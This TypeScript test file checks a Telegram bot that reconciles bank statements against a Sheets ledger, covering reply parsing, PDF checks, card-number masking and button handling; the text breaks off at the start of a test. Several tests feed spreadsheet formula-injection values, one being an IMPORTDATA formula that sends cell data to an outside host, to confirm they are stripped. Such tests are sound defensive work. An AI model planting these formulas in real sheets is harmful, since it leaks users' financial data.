/**
 * Statement reconcile tests: reading the model's reply, the Telegram message and buttons,
 * and the add, fix and close taps. Everything runs against in-memory fakes, so there are
 * no Telegram, Sheets or model calls.
 *
 * Usage:
 *   node --experimental-strip-types --import ./scripts/bench/register.mjs scripts/test-statement-reconcile.ts
 */

import assert from "node:assert/strict";
import {
  collectTransactionRowRefs,
  extraActiveCopies,
  isBlankLedgerRow,
  type FinanceTransaction,
  type TransactionInput,
} from "../lib/finance";
import type { UndoPayload } from "../lib/pending-actions";
import type { InlineKeyboardMarkup } from "../lib/telegram";
import { DocumentTooLargeError, MAX_DOCUMENT_BYTES } from "../lib/telegram-files";
import type { LedgerRow, ReconcileResult, StatementRow } from "../lib/statement-match";
import {
  MAX_STATEMENT_ROWS,
  StatementTooLongError,
  isEncryptedPdf,
  looksLikePdf,
  normaliseCategory,
  parseStatementReply,
  type StatementRead,
  type StatementReadResult,
} from "../lib/statement-reader";
import {
  MAX_AMOUNT_ONLY_SHOWN,
  MAX_MESSAGE_LENGTH,
  MAX_MISMATCH_SHOWN,
  MAX_MISMATCH_STORED,
  MAX_MISSING_SHOWN,
  MAX_MISSING_STORED,
  MAX_SKIPPED_SHOWN,
  MAX_STATE_LENGTH,
  buildReconcileKeyboard,
  buildReconcileState,
  decideFix,
  formatReconcileMessage,
  handleReconcileCallback,
  handleStatementPdf,
  isPdfDocument,
  parseReconcileCallback,
  statementRowId,
  toLedgerRows,
  type FixOutcome,
  type ReconcileDeps,
  type ReconcileState,
} from "../lib/statement-reconcile";

let passed = 0;
let failed = 0;

async function test(name: string, fn: () => void | Promise<void>) {
  try {
    await fn();
    console.log(`  ✅ PASS: ${name}`);
    passed++;
  } catch (error) {
    console.error(`  ❌ FAIL: ${name}`);
    console.error(error instanceof Error ? error.message : error);
    failed++;
  }
}

const OWNER = 111;
const CHAT = 222;
const PDF = new TextEncoder().encode("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n");
const LOCKED_PDF = new TextEncoder().encode("%PDF-1.7\ntrailer\n<< /Encrypt 5 0 R >>\n");

function row(
  date: string,
  description: string,
  amount: number,
  extra: Partial<StatementRow> = {}
): StatementRow {
  return { date, description, amount, direction: "out", internal: false, category: "Other", ...extra };
}

function ledgerRow(
  transactionId: string,
  date: string,
  amount: number,
  description: string,
  extra: Partial<LedgerRow> = {}
): LedgerRow {
  return { transactionId, date, type: "expense", amount, currency: "SGD", description, ...extra };
}

/** One of each outcome: two missing (one income), one different amount, one match, one internal. */
function sampleStatement(): StatementRead {
  return {
    account: "DBS Multiplier 1234",
    accountType: "deposit",
    currency: "SGD",
    periodStart: "2026-12-01",
    periodEnd: "2026-12-31",
    openingBalance: 1000,
    closingBalance: 3923.73,
    unreadableRows: 0,
    rows: [
      row("2026-12-03", "FAIRPRICE XTRA", 6.57, { category: "Groceries" }),
      row("2026-12-05", "GRAB*RIDE", 14.2, { category: "Transport" }),
      row("2026-12-07", "KOUFU", 5.5, { category: "Dining" }),
      row("2026-12-10", "PAYLAH TOP-UP", 50, { internal: true }),
      row("2026-12-15", "SALARY ACME", 3000, { direction: "in", category: "Salary" }),
    ],
  };
}

function sampleLedger(): LedgerRow[] {
  return [
    ledgerRow("txn_a", "2026-12-07", 5.5, "Koufu lunch"),
    ledgerRow("txn_b", "2026-12-05", 12.4, "Grab ride"),
    ledgerRow("txn_c", "2026-12-20", 9, "Cash hawker"),
  ];
}

/** A statement with just these rows and no balances to check. */
function statementOf(rows: StatementRow[]): StatementRead {
  return { ...sampleStatement(), openingBalance: undefined, closingBalance: undefined, rows };
}

interface FakeOptions {
  pdf?: Uint8Array;
  download?: Error;
  read?: StatementReadResult | Error;
  ledger?: LedgerRow[];
  ledgerUnreadable?: number;
  rates?: Record<string, number>;
}

/** In-memory Telegram, ledger and saved state. Saved state is copied, as a sheet would. */
function createFake(options: FakeOptions = {}) {
  const sent: Array<{ text: string; keyboard?: InlineKeyboardMarkup }> = [];
  const edits: Array<{ text: string; keyboard?: InlineKeyboardMarkup }> = [];
  const removedKeyboards: number[] = [];
  const answers: string[] = [];
  const started: number[] = [];
  const completed: string[] = [];
  const reports: string[] = [];
  const states = new Map<string, { userId: number; state: ReconcileState }>();
  const ledger: LedgerRow[] = options.ledger ?? sampleLedger();
  const added: TransactionInput[][] = [];
  const duplicateChecks: string[][] = [];
  const fixes: Array<{ transactionId: string; expected: unknown; next: unknown }> = [];
  const undos: UndoPayload[] = [];
  const calls = { download: 0, read: 0, existingIds: 0 };
  const switches = {
    dropStateUpdates: false,
    ledgerError: false,
    existingIdsError: false,
    editError: false,
    undoError: false,
    duplicateCheckError: false,
    duplicatesRemoved: 0,
    /** Forces what Fix reports; when null the fake ledger decides, as the real one would. */
    fixOutcome: null as FixOutcome | null,
    failStateUpdates: false,
    holdExistingIds: null as Promise<void> | null,
  };

  const deps: ReconcileDeps = {
    send: async (_chatId, text, keyboard) => {
      sent.push({ text, keyboard });
    },
    edit: async (_chatId, _messageId, text, keyboard) => {
      if (switches.editError) throw new Error("message is not modified");
      edits.push({ text, keyboard });
    },
    removeKeyboard: async (_chatId, messageId) => {
      removedKeyboards.push(messageId);
    },
    answer: async (_callbackId, text) => {
      answers.push(text ?? "");
    },
    downloadPdf: async () => {
      calls.download++;
      if (options.download) throw options.download;
      return options.pdf ?? PDF;
    },
    readStatement: async () => {
      calls.read++;
      const read = options.read ?? { kind: "statement", statement: sampleStatement() };
      if (read instanceof Error) throw read;
      return structuredClone(read);
    },
    loadLedger: async () => {
      if (switches.ledgerError) throw new Error("Sheets is down");
      return { rows: structuredClone(ledger), unreadable: options.ledgerUnreadable ?? 0 };
    },
    convert: async (amount, from) => {
      const rate = options.rates?.[from];
      return rate === undefined ? undefined : Math.round(amount * rate * 100) / 100;
    },
    saveState: async (userId, state) => {
      const token = `00000000000000a${states.size}`;
      states.set(token, { userId, state: structuredClone(state) });
      return token;
    },
    loadState: async (token, userId) => {
      const saved = states.get(token);
      return saved && saved.userId === userId ? structuredClone(saved.state) : null;
    },
    updateState: async (token, userId, state) => {
      if (switches.failStateUpdates) throw new Error("Sheets is down");
      if (switches.dropStateUpdates) return;
      states.set(token, { userId, state: structuredClone(state) });
    },
    existingIds: async (ids) => {
      calls.existingIds++;
      if (switches.holdExistingIds) await switches.holdExistingIds;
      if (switches.existingIdsError) throw new Error("Sheets is down");
      return new Set(ids.filter((id) => ledger.some((item) => item.transactionId === id)));
    },
    addRows: async (rows) => {
      added.push(rows);
      for (const item of rows) {
        ledger.push({
          transactionId: item.transactionId ?? "",
          date: item.transactionDate ?? "",
          type: item.type,
          amount: item.amount,
          currency: item.currency,
          description: item.description,
        });
      }
    },
    removeDuplicates: async (ids) => {
      duplicateChecks.push(ids);
      if (switches.duplicateCheckError) throw new Error("Sheets is down");
      return switches.duplicatesRemoved;
    },
    fixAmount: async (transactionId, expected, next) => {
      if (switches.fixOutcome) return switches.fixOutcome;
      const held = ledger.find((item) => item.transactionId === transactionId);
      const decision = decideFix(
        held ? { amount: String(held.amount), currency: held.currency, status: "active" } : null,
        expected,
        next
      );
      if (decision !== "write" || !held) return decision === "write" ? "gone" : decision;
      held.amount = next.amount;
      held.currency = next.currency;
      fixes.push({ transactionId, expected, next });
      return "updated";
    },
    registerUndo: async (_userId, action) => {
      if (switches.undoError) throw new Error("undo store is down");
      undos.push(action);
    },
    markStarted: async (updateId) => {
      started.push(updateId);
    },
    markCompleted: async (_updateId, status) => {
      completed.push(status);
    },
    report: async (event) => {
      reports.push(event);
    },
  };

  return {
    deps, sent, edits, removedKeyboards, answers, started, completed, reports, states, ledger,
    added, duplicateChecks, fixes, undos, calls, switches,
  };
}

type Fake = ReturnType<typeof createFake>;

async function sendStatement(fake: Fake, fileSize?: number) {
  await handleStatementPdf(
    { chatId: CHAT, userId: OWNER, fileId: "file-1", fileSize, updateId: 1 },
    fake.deps
  );
}

/** Sends the statement and returns the token the new list's buttons carry. */
async function openList(fake: Fake): Promise<string> {
  const before = fake.states.size;
  await sendStatement(fake);
  const token = [...fake.states.keys()][before];
  assert.ok(token, "a list should have been saved");
  return token;
}

async function tap(fake: Fake, data: string, userId = OWNER) {
  await handleReconcileCallback(
    { callbackId: "cb", callbackData: data, userId, chatId: CHAT, messageId: 9, updateId: 2 },
    fake.deps
  );
}

function buttonTexts(keyboard?: InlineKeyboardMarkup): string[] {
  return (keyboard?.inline_keyboard ?? []).flat().map((button) => button.text);
}

function lastOf<T>(items: T[]): T {
  return items[items.length - 1];
}

function reply(rows: unknown[], extra: Record<string, unknown> = {}): string {
  return JSON.stringify({
    kind: "statement",
    account: " DBS Multiplier 1234 ",
    accountType: "deposit",
    currency: "SGD",
    periodStart: "2026-12-01",
    periodEnd: "2026-12-31",
    openingBalance: 1000,
    closingBalance: 990,
    rows,
    ...extra,
  });
}

async function main() {
  console.log("\n🧪 Statement reconcile tests\n");

  // ---- reading the model's reply ----

  await test("a reply becomes statement rows with direction and internal flags", () => {
    const result = parseStatementReply(
      reply([
        { d: "2026-12-03", t: " FAIRPRICE XTRA ", a: 6.57, o: true, i: false, c: "groceries" },
        { d: "2026-12-15", t: "SALARY", a: 3000, o: false, i: false, c: "Salary" },
        { d: "2026-12-10", t: "PAYLAH TOP-UP", a: 50, o: true, i: true, c: "Other" },
      ])
    );
    assert.equal(result.kind, "statement");
    if (result.kind !== "statement") return;
    assert.equal(result.statement.account, "DBS Multiplier 1234");
    assert.deepEqual(result.statement.rows[0], {
      date: "2026-12-03",
      description: "FAIRPRICE XTRA",
      amount: 6.57,
      direction: "out",
      internal: false,
      category: "Groceries",
    });
    assert.equal(result.statement.rows[1].direction, "in");
    assert.equal(result.statement.rows[2].internal, true);
    assert.equal(result.statement.openingBalance, 1000);
    assert.equal(result.statement.unreadableRows, 0);
  });

  await test("the period is put in order and widened to cover every row", () => {
    const result = parseStatementReply(
      reply(
        [
          { d: "2026-11-29", t: "EARLY", a: 1, o: true, i: false, c: "Other" },
          { d: "2027-01-02", t: "LATE", a: 1, o: true, i: false, c: "Other" },
        ],
        { periodStart: "2026-12-31", periodEnd: "2026-12-01" }
      )
    );
    assert.equal(result.kind, "statement");
    if (result.kind !== "statement") return;
    assert.equal(result.statement.periodStart, "2026-11-29");
    assert.equal(result.statement.periodEnd, "2027-01-02");
  });

  await test("a null balance is read as no balance", () => {
    const result = parseStatementReply(reply([], { openingBalance: null, closingBalance: null }));
    assert.equal(result.kind, "statement");
    if (result.kind !== "statement") return;
    assert.equal(result.statement.openingBalance, undefined);
    assert.equal(result.statement.closingBalance, undefined);
  });

  await test("a reply wrapped in a code fence is still read", () => {
    const result = parseStatementReply("```json\n" + reply([]) + "\n```");
    assert.equal(result.kind, "statement");
  });

  await test("a file that is not a statement is passed through with its message", () => {
    const result = parseStatementReply('{"kind":"not_statement","message":"This is a receipt."}');
    assert.deepEqual(result, { kind: "not_statement", message: "This is a receipt." });
  });

  await test("an odd row is counted as unreadable, not allowed to sink the statement", () => {
    const good = { d: "2026-12-03", t: "SHOP", a: 12, o: true, i: false, c: "Other" };
    const result = parseStatementReply(
      reply([
        good,
        { ...good, d: "3 Dec" },
        { ...good, a: -5 },
        { ...good, a: "6.57" },
        { ...good, t: "FEE WAIVER", a: 0 },
        "not a row",
      ])
    );
    assert.equal(result.kind, "statement");
    if (result.kind !== "statement") return;
    assert.equal(result.statement.rows.length, 1, "the zero row moves no money and is dropped");
    assert.equal(result.statement.unreadableRows, 4);
  });

  await test("a reply with no JSON or a broken header is rejected", () => {
    assert.throws(() => parseStatementReply("I could not read this file."));
    assert.throws(() => parseStatementReply(reply([], { currency: "dollars" })));
    assert.throws(() => parseStatementReply(reply([], { periodStart: "December" })));
  });

  await test("more rows than one reply can hold is reported as too long", () => {
    const one = { d: "2026-12-03", t: "SHOP", a: 12, o: true, i: false, c: "Other" };
    const rows = Array.from({ length: MAX_STATEMENT_ROWS + 1 }, () => one);
    assert.throws(() => parseStatementReply(reply(rows)), StatementTooLongError);
  });

  await test("a category is always one of the known ones", () => {
    assert.equal(normaliseCategory(" dining "), "Dining");
    assert.equal(normaliseCategory("Crypto"), "Other");
    assert.equal(normaliseCategory(""), "Other");
    assert.equal(normaliseCategory('=IMPORTDATA("http://x.co/"&A2)'), "Other");
  });

  // ---- small checks ----

  await test("PDF and password checks read the file's own markers", () => {
    assert.equal(looksLikePdf(PDF), true);
    assert.equal(looksLikePdf(new TextEncoder().encode("PK\u0003\u0004 not a pdf")), false);
    assert.equal(isEncryptedPdf(PDF), false);
    assert.equal(isEncryptedPdf(LOCKED_PDF), true);
  });

  await test("a document counts as a PDF by type or by file name", () => {
    assert.equal(isPdfDocument({ mime_type: "application/pdf" }), true);
    assert.equal(isPdfDocument({ file_name: "Statement DEC.PDF" }), true);
    assert.equal(isPdfDocument({ mime_type: "image/jpeg", file_name: "photo.jpg" }), false);
    assert.equal(isPdfDocument({}), false);
  });

  await test("button data is parsed strictly", () => {
    const token = "00000000000000a0";
    assert.deepEqual(parseReconcileCallback(`recon:${token}:a:3`), { token, op: "add", index: 3 });
    assert.deepEqual(parseReconcileCallback(`recon:${token}:a:99`), { token, op: "add", index: 99 });
    assert.deepEqual(parseReconcileCallback(`recon:${token}:f:0`), { token, op: "fix", index: 0 });
    assert.deepEqual(parseReconcileCallback(`recon:${token}:n:2`), { token, op: "addnew", index: 2 });
    assert.deepEqual(parseReconcileCallback(`recon:${token}:all`), { token, op: "all" });
    assert.deepEqual(parseReconcileCallback(`recon:${token}:x`), { token, op: "close" });
    for (const bad of [
      "",
      "recon",
      `recon:${token}`,
      `recon:${token}:a`,
      `recon:${token}:a:-1`,
      `recon:${token}:a:1.5`,
      `recon:${token}:a:100`,
      `recon:${token}:z:1`,
      `recon:${token}:toString:1`,
      `recon:${token}:all:1`,
      "recon:short:a:1",
      `recon:${token.toUpperCase()}:a:1`,
      `other:${token}:a:1`,
    ]) {
      assert.equal(parseReconcileCallback(bad), null, JSON.stringify(bad));
    }
  });

  await test("ledger rows are mapped, and the ones that cannot be read are counted", () => {
    const base: FinanceTransaction = {
      rowNumber: 2,
      transactionId: "txn_1",
      timestamp: "07 Dec 2026 @ 1:05 PM",
      type: "expense",
      amount: "1,234.50",
      currency: "sgd",
      category: "Dining",
      description: "Koufu",
      status: "active",
      deletedAt: "",
    };
    const mapped = toLedgerRows([
      base,
      { ...base, transactionId: "txn_2", timestamp: "not a date" },
      { ...base, transactionId: "txn_3", amount: "abc" },
      { ...base, transactionId: "txn_4", type: "transfer" },
      { ...base, transactionId: "txn_5", type: "Income", amount: "50", currency: "" },
      { ...base, transactionId: "txn_6", type: "Expenses", amount: "S$5.50" },
    ]);
    assert.deepEqual(mapped.rows, [
      ledgerRow("txn_1", "2026-12-07", 1234.5, "Koufu"),
      ledgerRow("txn_5", "2026-12-07", 50, "Koufu", { type: "income" }),
      ledgerRow("txn_6", "2026-12-07", 5.5, "Koufu"),
    ]);
    assert.equal(mapped.unreadable, 3);
  });

  // ---- sending a statement ----

  await test("a statement is compared and reported with buttons for the open rows", async () => {
    const fake = createFake();
    await sendStatement(fake);

    assert.deepEqual(fake.started, [1], "the update is recorded before the slow read");
    assert.equal(fake.sent.length, 2);
    assert.match(fake.sent[0].text, /Reading your statement/);

    const { text, keyboard } = fake.sent[1];
    assert.match(text, /DBS Multiplier 1234/);
    assert.match(text, /1 Dec 2026 to 31 Dec 2026/);
    assert.match(text, /5 rows read/);
    assert.match(text, /• 1 already in your ledger\n/);
    assert.match(text, /• 1 skipped as transfers/);
    assert.match(text, /• 2 not in your ledger/);
    assert.match(text, /• 1 with a different amount/);
    assert.match(text, /add up to the statement's closing balance/);
    assert.match(text, /1\. 03 Dec · FAIRPRICE XTRA · \$6\.57 · Groceries/);
    assert.match(text, /2\. 15 Dec · SALARY ACME · \+\$3000\.00 · Salary/);
    assert.match(text, /D1\. 05 Dec · GRAB\*RIDE · \$14\.20 on the statement\n {4}ledger has 05 Dec · Grab ride · \$12\.40/);
    assert.match(text, /Skipped as transfers, card payments or top-ups:\n• 10 Dec · PAYLAH TOP-UP · \$50\.00/);
    assert.match(text, /1 ledger row from this period is not on this statement/);
    assert.doesNotMatch(text, /Every row/);

    assert.deepEqual(buttonTexts(keyboard), [
      "➕ 1", "➕ 2", "✏️ D1 fix", "➕ D1 add", "➕ Add these 2", "Done",
    ]);
    assert.equal(fake.states.size, 1);
    assert.deepEqual(fake.completed, ["statement_reconciled"]);
    assert.equal(fake.added.length, 0, "reading a statement never writes to the ledger");
  });

  await test("a fully confirmed statement says every row is in the ledger", async () => {
    const statement = sampleStatement();
    statement.rows = [statement.rows[2]];
    statement.openingBalance = 100;
    statement.closingBalance = 94.5;
    const fake = createFake({ read: { kind: "statement", statement } });
    await sendStatement(fake);

    assert.match(fake.sent[1].text, /✅ Every row on this statement is in your ledger\./);
    assert.equal(fake.sent[1].keyboard, undefined);
    assert.equal(fake.states.size, 0);
    assert.deepEqual(fake.completed, ["statement_clean"]);
  });

  await test("nothing to add is not called complete when something was left unconfirmed", async () => {
    const koufu = row("2026-12-07", "KOUFU", 5.5);
    const cases: Array<{ name: string; statement: StatementRead; ledger?: LedgerRow[]; ledgerUnreadable?: number; note: RegExp }> = [
      {
        name: "no closing balance",
        statement: statementOf([koufu]),
        note: /no closing balance to check/,
      },
      {
        name: "totals off",
        statement: { ...statementOf([koufu]), openingBalance: 100, closingBalance: 80 },
        note: /\$14\.50 off the statement's closing balance/,
      },
      {
        name: "a skipped internal row",
        statement: {
          ...statementOf([koufu, row("2026-12-09", "UNIQLO ION", 59.9, { internal: true })]),
          openingBalance: 100,
          closingBalance: 34.6,
        },
        note: /• 09 Dec · UNIQLO ION · \$59\.90/,
      },
      {
        name: "a match on amount and date only",
        statement: {
          ...statementOf([row("2026-12-08", "SHENG SIONG", 20)]),
          openingBalance: 100,
          closingBalance: 80,
        },
        ledger: [ledgerRow("txn_l", "2026-12-08", 20, "Lunch with Ben")],
        note: /• 08 Dec · SHENG SIONG \$20\.00 = Lunch with Ben/,
      },
      {
        name: "an unreadable statement row",
        statement: { ...statementOf([koufu]), openingBalance: 100, closingBalance: 94.5, unreadableRows: 1 },
        note: /1 statement row could not be read, so it is not compared/,
      },
      {
        name: "unreadable ledger rows",
        statement: { ...statementOf([koufu]), openingBalance: 100, closingBalance: 94.5 },
        ledgerUnreadable: 2,
        note: /2 ledger rows have a date, type or amount I could not read/,
      },
    ];

    for (const item of cases) {
      const fake = createFake({
        read: { kind: "statement", statement: item.statement },
        ledger: item.ledger,
        ledgerUnreadable: item.ledgerUnreadable,
      });
      await sendStatement(fake);
      const text = fake.sent[1].text;
      assert.doesNotMatch(text, /Every row on this statement/, item.name);
      assert.match(text, /Nothing to add: every row I compared/, item.name);
      assert.match(text, item.note, item.name);
      assert.equal(fake.states.size, 0, item.name);
    }
  });

  await test("a match on amount and date alone is counted apart from a named match", async () => {
    const statement = statementOf([row("2026-12-07", "KOUFU", 5.5), row("2026-12-08", "SHENG SIONG", 21.3)]);
    const ledger = [
      ledgerRow("txn_a", "2026-12-07", 5.5, "Koufu lunch"),
      ledgerRow("txn_b", "2026-12-08", 21.3, "Groceries"),
    ];
    const fake = createFake({ read: { kind: "statement", statement }, ledger });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /• 2 already in your ledger \(1 on amount and date only\)/);
  });

  await test("rows that do not add up to the closing balance are flagged with the gap", async () => {
    const statement = sampleStatement();
    statement.closingBalance = 3900;
    const fake = createFake({ read: { kind: "statement", statement } });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /\$23\.73 off the statement's closing balance/);
  });

  await test("a statement in another currency says what cannot be matched", async () => {
    const statement = { ...statementOf([row("2026-12-07", "CAFE", 5.5)]), currency: "USD" };
    const fake = createFake({ read: { kind: "statement", statement }, ledger: [] });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /This statement is in USD\. Ledger rows kept in another currency cannot be matched/);
    assert.match(fake.sent[1].text, /1\. 07 Dec · CAFE · USD 5\.50 · Other/);
  });

  await test("a password-protected PDF is refused before the model sees it", async () => {
    const fake = createFake({ pdf: LOCKED_PDF });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /password protected/);
    assert.equal(fake.calls.read, 0);
    assert.deepEqual(fake.completed, ["statement_encrypted"]);
  });

  await test("a file that is not a PDF inside is refused", async () => {
    const fake = createFake({ pdf: new TextEncoder().encode("hello") });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /isn't a PDF/);
    assert.equal(fake.calls.read, 0);
  });

  await test("an oversized file is refused without downloading it", async () => {
    const fake = createFake();
    await sendStatement(fake, MAX_DOCUMENT_BYTES + 1);
    assert.equal(fake.calls.download, 0);
    assert.equal(fake.sent.length, 1);
    assert.match(fake.sent[0].text, /too large/);
    assert.deepEqual(fake.completed, ["statement_too_large"]);
  });

  await test("a download that turns out too large says so", async () => {
    const fake = createFake({ download: new DocumentTooLargeError() });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /too large/);
    assert.deepEqual(fake.reports, []);
  });

  await test("a failed download is reported and nothing is read", async () => {
    const fake = createFake({ download: new Error("Telegram is down") });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /couldn't download/);
    assert.deepEqual(fake.reports, ["statement.download_failed"]);
    assert.equal(fake.calls.read, 0);
  });

  await test("a failed read says nothing was changed", async () => {
    const fake = createFake({ read: new Error("model error") });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /Nothing was changed/);
    assert.deepEqual(fake.reports, ["statement.read_failed"]);
    assert.deepEqual(fake.completed, ["statement_read_error"]);
    assert.equal(fake.states.size, 0);
  });

  await test("a statement too long for one reply asks for fewer pages", async () => {
    const fake = createFake({ read: new StatementTooLongError() });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /few pages at a time/);
    assert.deepEqual(fake.reports, []);
  });

  await test("a file that is not a statement is named as such", async () => {
    const fake = createFake({ read: { kind: "not_statement", message: "This is a receipt." } });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /doesn't look like a bank or card statement\. This is a receipt\./);
    assert.equal(fake.states.size, 0);
  });

  await test("a statement whose rows were all unreadable says so", async () => {
    const statement = { ...statementOf([]), unreadableRows: 3 };
    const fake = createFake({ read: { kind: "statement", statement } });
    await sendStatement(fake);
    assert.match(fake.sent[1].text, /couldn't read any of the rows/);
    assert.deepEqual(fake.completed, ["statement_empty"]);
  });

  await test("an unreadable ledger is never reported as missing rows", async () => {
    const fake = createFake();
    fake.switches.ledgerError = true;
    await sendStatement(fake);
    assert.equal(fake.sent.length, 2);
    assert.match(fake.sent[1].text, /couldn't read your ledger/);
    assert.doesNotMatch(fake.sent[1].text, /not in your ledger/);
    assert.equal(fake.states.size, 0);
    assert.deepEqual(fake.reports, ["statement.ledger_unreadable"]);
    assert.deepEqual(fake.completed, ["statement_ledger_unreadable"]);
  });

  await test("a ledger row in another currency matches through its converted amount", async () => {
    const statement = statementOf([row("2026-12-09", "AMAZON US", 13.6)]);
    const ledger = () => [ledgerRow("txn_usd", "2026-12-09", 10, "Amazon order", { currency: "USD" })];

    const withRate = createFake({ read: { kind: "statement", statement }, ledger: ledger(), rates: { USD: 1.34 } });
    await sendStatement(withRate);
    assert.match(withRate.sent[1].text, /• 1 already in your ledger\n/);
    assert.doesNotMatch(withRate.sent[1].text, /not in your ledger/);

    const noRate = createFake({ read: { kind: "statement", statement }, ledger: ledger() });
    await sendStatement(noRate);
    assert.match(noRate.sent[1].text, /• 1 with a different amount/);
    assert.match(noRate.sent[1].text, /ledger has 09 Dec · Amazon order · USD 10\.00/);
  });

  await test("card and account numbers are masked before anything is saved or shown", async () => {
    const statement = statementOf([
      row("2026-12-03", "PAYMENT 4111 2222 3333 4444 SHOP", 20),
      row("2026-12-04", "TRANSFER TO 123-45678-9 JOHN", 30),
    ]);
    statement.account = "DBS Multiplier 123-45678-9";
    const fake = createFake({ read: { kind: "statement", statement }, ledger: [] });
    const token = await openList(fake);
    const saved = fake.states.get(token)?.state;
    assert.ok(saved);
    assert.equal(saved.account, "DBS Multiplier ****6789");
    assert.doesNotMatch(saved.missing[0].description, /4111/);
    assert.match(saved.missing[0].description, /4444/);
    assert.equal(saved.missing[1].description, "TRANSFER TO ****6789 JOHN");
    assert.doesNotMatch(fake.sent[1].text, /4111|45678/);
  });

  await test("bank text that looks like a spreadsheet formula never reaches the sheet", async () => {
    const statement = statementOf([
      row("2026-12-03", '=HYPERLINK("http://x") SHOP', 20, { category: '=IMPORTDATA("http://x.co/"&A2)' }),
      row("2026-12-04", "+65 9123 4567 TRANSFER", 30, { category: "dining" }),
      row("2026-12-05", "=+-@", 40),
    ]);
    const fake = createFake({ read: { kind: "statement", statement }, ledger: [] });
    const token = await openList(fake);
    const saved = fake.states.get(token)?.state;
    assert.ok(saved);
    assert.equal(saved.missing[0].description, 'HYPERLINK("http://x") SHOP');
    assert.equal(saved.missing[0].category, "Other");
    assert.equal(saved.missing[1].description, "65 9123 4567 TRANSFER");
    assert.equal(saved.missing[1].category, "Dining");
    assert.equal(saved.missing[2].description, "Unknown");

    await tap(fake, `recon:${token}:all`);
    for (const item of fake.added[0]) {
      assert.doesNotMatch(item.description, /^[=+\-@]/);
      assert.doesNotMatch(item.category, /^[=+\-@]/);
    }
  });

  await test("a long list shows the first rows and brings up the next as they are handled", async () => {
    const rows = Array.from({ length: 40 }, (_, index) =>
      row(`2026-12-${String((index % 28) + 1).padStart(2, "0")}`, `MERCHANT NUMBER ${index} WITH A VERY LONG TRADING NAME`, 100 + index)
    );
    const fake = createFake({ read: { kind: "statement", statement: statementOf(rows) }, ledger: [] });
    const token = await openList(fake);

    const saved = fake.states.get(token)?.state;
    assert.ok(saved);
    assert.equal(saved.missing.length, 40);
    assert.match(fake.sent[1].text, /…25 more will appear as you handle these\./);
    assert.deepEqual(buttonTexts(fake.sent[1].keyboard).slice(-2), [`➕ Add these ${MAX_MISSING_SHOWN}`, "Done"]);
    assert.equal(buttonTexts(fake.sent[1].keyboard).length, MAX_MISSING_SHOWN + 2);

    await tap(fake, `recon:${token}:all`);
    assert.equal(fake.added[0].length, MAX_MISSING_SHOWN, "only the rows on screen are added");
    assert.match(fake.edits[0].text, /…10 more will appear as you handle these\.\n✅ 15 handled\./);
    assert.equal(buttonTexts(fake.edits[0].keyboard)[0], "➕ 16");
  });

  await test("rows past the saved list are counted, not silently lost", async () => {
    const rows = Array.from({ length: 130 }, (_, index) =>
      row(`2026-12-${String((index % 28) + 1).padStart(2, "0")}`, `SHOP ${index}`, 100 + index)
    );
    const fake = createFake({ read: { kind: "statement", statement: statementOf(rows) }, ledger: [] });
    const token = await openList(fake);
    const saved = fake.states.get(token)?.state;
    assert.ok(saved);
    assert.equal(saved.missing.length, MAX_MISSING_STORED);
    assert.equal(saved.missingTotal, 130);
    assert.match(fake.sent[1].text, /30 more did not fit this list\. Send the statement again after these\./);
  });

  await test("the saved list is trimmed to fit one sheet cell, keeping the true counts", () => {
    const statement = statementOf([]);
    const missing = Array.from({ length: 150 }, (_, index) => row("2026-12-03", `SHOP ${index} ${"X".repeat(70)}`, 10 + index));
    const matched = Array.from({ length: 300 }, (_, index) => ({
      statement: row("2026-12-04", "KOUFU", 5),
      ledger: ledgerRow(`txn_${String(index).padStart(3, "0")}_${"a".repeat(120)}`, "2026-12-04", 5, "Koufu"),
    }));
    const result: ReconcileResult = { matched, mismatched: [], missing, internal: [], ledgerOnly: [] };
    const state = buildReconcileState(statement, result);
    assert.ok(JSON.stringify(state).length <= MAX_STATE_LENGTH);
    assert.ok(state.missing.length < MAX_MISSING_STORED);
    assert.ok(state.missing.length >= MAX_MISSING_SHOWN);
    assert.equal(state.missingTotal, 150);
    assert.equal(state.usedLedgerIds.length, 300, "the pairing record is never trimmed");
  });

  await test("the fullest possible message stays under Telegram's limit untruncated", () => {
    const long = "W".repeat(80);
    const state: ReconcileState = {
      account: long,
      currency: "USD",
      periodStart: "2026-12-01",
      periodEnd: "2026-12-31",
      read: 300,
      unreadable: 12,
      matched: 200,
      amountOnly: 150,
      internal: 20,
      ledgerOnly: 99,
      ledgerUnreadable: 12,
      missingTotal: 160,
      mismatchTotal: 40,
      totals: "off",
      totalsDifference: -123456.78,
      missing: Array.from({ length: MAX_MISSING_STORED }, (_, index) => ({
        date: "2026-12-28",
        description: long,
        amount: 123456.78,
        direction: "in" as const,
        category: "Entertainment",
        done: index === 0,
      })),
      mismatched: Array.from({ length: MAX_MISMATCH_STORED }, (_, index) => ({
        date: "2026-12-28",
        description: long,
        statementAmount: 123456.78,
        direction: "out" as const,
        category: "Entertainment",
        transactionId: `txn_${index}`,
        ledgerDate: "2026-12-28",
        ledgerDescription: long,
        ledgerAmount: 123456.78,
        ledgerCurrency: "USD",
        done: index === 0,
      })),
      amountOnlyRows: Array.from({ length: MAX_AMOUNT_ONLY_SHOWN }, () => ({
        date: "2026-12-28",
        description: long,
        amount: 123456.78,
        other: long,
      })),
      skippedRows: Array.from({ length: MAX_SKIPPED_SHOWN }, () => ({
        date: "2026-12-28",
        description: long,
        amount: 123456.78,
      })),
      usedLedgerIds: [],
    };
    const text = formatReconcileMessage(state);
    assert.ok(text.length < MAX_MESSAGE_LENGTH, `message is ${text.length} characters`);
    assert.match(text, /paid from another account\.$/);
    const keyboard = buildReconcileKeyboard("00000000000000a0", state);
    const buttons = (keyboard?.inline_keyboard ?? []).flat();
    assert.equal(buttons.length, MAX_MISSING_SHOWN + MAX_MISMATCH_SHOWN * 2 + 2);
    assert.ok(buttons.length <= 100, "Telegram allows 100 buttons");
    for (const button of buttons) {
      assert.ok(button.callback_data.length <= 64, button.callback_data);
    }
  });

  // ---- tapping the buttons ----

  await test("adding one row writes it once, with a fixed id, and takes it off the list", async () => {
